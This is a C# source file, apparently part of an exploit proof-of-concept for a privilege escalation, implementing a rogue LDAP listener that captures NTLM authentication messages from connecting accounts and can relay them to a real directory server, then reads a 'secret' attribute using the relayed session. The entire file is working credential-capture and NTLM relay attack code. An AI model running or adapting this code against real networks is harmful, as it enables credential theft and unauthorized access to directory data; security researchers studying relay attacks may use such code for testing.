using System.Collections.Concurrent;
using System.Net;
using System.Net.Sockets;
using System.Security.Cryptography;

namespace Eop439R3;

public sealed class NtlmListener : IDisposable
{
    private readonly string _ip;
    private readonly int _port;
    private readonly bool _relay;
    private readonly string _dirHost;
    private readonly int _dirPort;
    private readonly string _secretBase;
    private TcpListener? _listener;
    private volatile bool _disposed;
    private int _connections;
    private int _type3;
    private int _svcType3;
    private int _machineType3;
    private int _relayAuth;
    private int _relayRead;
    private int _roundCompleted;
    private readonly ConcurrentQueue<NtlmCapture> _captures = new();
    private readonly ConcurrentQueue<string> _relaySecrets = new();

    public NtlmListener(string ip, int port, bool relay, string dirHost, int dirPort, string secretBase)
    {
        _ip = ip; _port = port; _relay = relay; _dirHost = dirHost; _dirPort = dirPort; _secretBase = secretBase;
    }

    public int Connections => Volatile.Read(ref _connections);
    public int Type3Count => Volatile.Read(ref _type3);
    public int SvcType3Count => Volatile.Read(ref _svcType3);
    public int MachineType3Count => Volatile.Read(ref _machineType3);
    public int RelayAuthCount => Volatile.Read(ref _relayAuth);
    public int RelayReadCount => Volatile.Read(ref _relayRead);

    public void BeginRound() => Interlocked.Exchange(ref _roundCompleted, 0);

    public void Start()
    {
        _listener = new TcpListener(IPAddress.Parse(_ip), _port);
        _listener.Start();
        _ = Task.Run(Loop);
    }

    private async Task Loop()
    {
        while (!_disposed)
        {
            TcpClient client;
            try { client = await _listener!.AcceptTcpClientAsync(); }
            catch { break; }
            Interlocked.Increment(ref _connections);
            _ = Task.Run(() => Handle(client));
        }
    }

    private void Handle(TcpClient client)
    {
        if (Volatile.Read(ref _roundCompleted) != 0)
        {
            try { client.Close(); } catch { }
            return;
        }
        TcpClient? target = null;
        Stream? ts = null;
        int targetMsgId = 1;
        try
        {
            using (client)
            {
                using var stream = client.GetStream();
                stream.ReadTimeout = 4000;
                stream.WriteTimeout = 4000;
                while (true)
                {
                    if (!Ber.ReadMessage(stream, out byte[] msg)) break;
                    if (!Ber.TryParseMessage(msg, out int messageId, out byte opTag, out byte[] opContent)) break;
                    if (opTag == 0x63)
                    {
                        Ber.TryParseSearchBase(opContent, out string baseDn);
                        if (baseDn.Length == 0)
                        {
                            Send(stream, Ber.RootDseResponse(messageId, "tenant.corp.example", "DC=corp,DC=example"));
                            Send(stream, Ber.Message(messageId, Ber.ResponseOp(0x65, 0)));
                        }
                        else
                        {
                            Send(stream, Ber.Message(messageId, Ber.ResponseOp(0x65, 0)));
                        }
                    }
                    else if (opTag == 0x60)
                    {
                        if (!Ber.TryParseBindSasl(opContent, out string mechanism, out byte[] creds) || !Ntlm.TryGetType(creds, out int ntlmType))
                        {
                            Send(stream, Ber.Message(messageId, Ber.ResponseOp(0x61, 49, "invalid credentials")));
                            continue;
                        }
                        if (ntlmType == 1)
                        {
                            if (_relay)
                            {
                                if (target == null)
                                {
                                    target = new TcpClient(_dirHost, _dirPort);
                                    ts = target.GetStream();
                                    ts.ReadTimeout = 6000;
                                    ts.WriteTimeout = 6000;
                                }
                                Send(ts!, Ber.SaslBindMessage(targetMsgId++, "GSS-SPNEGO", creds));
                                if (ReadOne(ts!, out _, out byte top, out byte[] toc) && top == 0x61 && Ber.TryParseBindResponseSasl(toc, out int trc, out byte[] serverCreds) && trc == 14 && serverCreds.Length > 0)
                                {
                                    Send(stream, Ber.BindSaslResponse(messageId, 14, serverCreds));
                                }
                                else
                                {
                                    Send(stream, Ber.Message(messageId, Ber.ResponseOp(0x61, 49, "relay target failed")));
                                    break;
                                }
                            }
                            else
                            {
                                byte[] challenge = RandomNumberGenerator.GetBytes(8);
                                byte[] type2 = Ntlm.BuildChallenge(creds, challenge, "corp", "tenant");
                                Send(stream, Ber.BindSaslResponse(messageId, 14, type2));
                            }
                        }
                        else if (ntlmType == 3 && Ntlm.TryParseType3(creds, out NtlmType3? t3) && t3 != null)
                        {
                            Interlocked.Increment(ref _type3);
                            if (t3.User.Equals("svc-ldap", StringComparison.OrdinalIgnoreCase)) Interlocked.Increment(ref _svcType3);
                            if (t3.User.EndsWith("$", StringComparison.Ordinal)) Interlocked.Increment(ref _machineType3);
                            _captures.Enqueue(new NtlmCapture { User = t3.User, Domain = t3.Domain, Workstation = t3.Workstation, Bytes = t3.Bytes, Hex = t3.Hex, Raw = creds });
                            if (_relay && target != null && ts != null)
                            {
                                Send(ts, Ber.SaslBindMessage(targetMsgId++, "GSS-SPNEGO", creds));
                                int trc = -1;
                                while (ReadOne(ts, out _, out byte top, out byte[] toc))
                                {
                                    if (top == 0x61 && Ber.TryParseBindResponseSasl(toc, out trc, out _)) break;
                                    if (top == 0x65) break;
                                }
                                if (trc == 0)
                                {
                                    Interlocked.Increment(ref _relayAuth);
                                    Send(ts, Ber.Message(targetMsgId++, Ber.SearchRequestOp(_secretBase, "secret")));
                                    string? secret = null;
                                    while (ReadOne(ts, out _, out byte sop, out byte[] soc))
                                    {
                                        if (sop == 0x64 && Ber.TryParseSearchEntry(soc, out _, out var vals) && vals.TryGetValue("secret", out var val)) secret = val;
                                        if (sop == 0x65) break;
                                    }
                                    if (secret != null)
                                    {
                                        _relaySecrets.Enqueue(secret);
                                        Interlocked.Increment(ref _relayRead);
                                    }
                                    Send(stream, Ber.Message(messageId, Ber.ResponseOp(0x61, 0)));
                                    Interlocked.Exchange(ref _roundCompleted, 1);
                                    break;
                                }
                                else
                                {
                                    Send(stream, Ber.Message(messageId, Ber.ResponseOp(0x61, 49, "invalid credentials")));
                                    break;
                                }
                            }
                            else
                            {
                                Send(stream, Ber.Message(messageId, Ber.ResponseOp(0x61, 0)));
                                Interlocked.Exchange(ref _roundCompleted, 1);
                                break;
                            }
                        }
                        else
                        {
                            Send(stream, Ber.Message(messageId, Ber.ResponseOp(0x61, 49, "invalid credentials")));
                        }
                    }
                    else if (opTag == 0x42)
                    {
                        break;
                    }
                    else
                    {
                        Send(stream, Ber.Message(messageId, Ber.ResponseOp((byte)(opTag + 1), 2, "unsupported")));
                    }
                }
            }
        }
        catch { }
        finally
        {
            try { ts?.Close(); } catch { }
            try { target?.Close(); } catch { }
        }
    }

    private static bool ReadOne(Stream s, out int messageId, out byte opTag, out byte[] opContent)
    {
        messageId = 0; opTag = 0; opContent = Array.Empty<byte>();
        if (!Ber.ReadMessage(s, out byte[] msg)) return false;
        return Ber.TryParseMessage(msg, out messageId, out opTag, out opContent);
    }

    private static void Send(Stream s, byte[] msg)
    {
        s.Write(msg, 0, msg.Length);
        s.Flush();
    }

    public bool WaitForConnection(int previousCount, int timeoutMs)
    {
        var sw = System.Diagnostics.Stopwatch.StartNew();
        while (sw.ElapsedMilliseconds < timeoutMs)
        {
            if (Connections > previousCount) return true;
            Thread.Sleep(20);
        }
        return Connections > previousCount;
    }

    public bool WaitForRelay(int previousAuth, int previousRead, int timeoutMs)
    {
        var sw = System.Diagnostics.Stopwatch.StartNew();
        while (sw.ElapsedMilliseconds < timeoutMs)
        {
            if (RelayAuthCount > previousAuth && RelayReadCount > previousRead) return true;
            Thread.Sleep(20);
        }
        return RelayAuthCount > previousAuth && RelayReadCount > previousRead;
    }

    public bool WaitForType3(int previousType3, int timeoutMs)
    {
        var sw = System.Diagnostics.Stopwatch.StartNew();
        while (sw.ElapsedMilliseconds < timeoutMs)
        {
            if (Type3Count > previousType3) return true;
            Thread.Sleep(20);
        }
        return Type3Count > previousType3;
    }

    public bool TryDequeue(out NtlmCapture? capture) => _captures.TryDequeue(out capture);

    public bool TryDequeueSecret(out string? secret) => _relaySecrets.TryDequeue(out secret);

    public void Dispose()
    {
        _disposed = true;
        try { _listener?.Stop(); } catch { }
    }
}
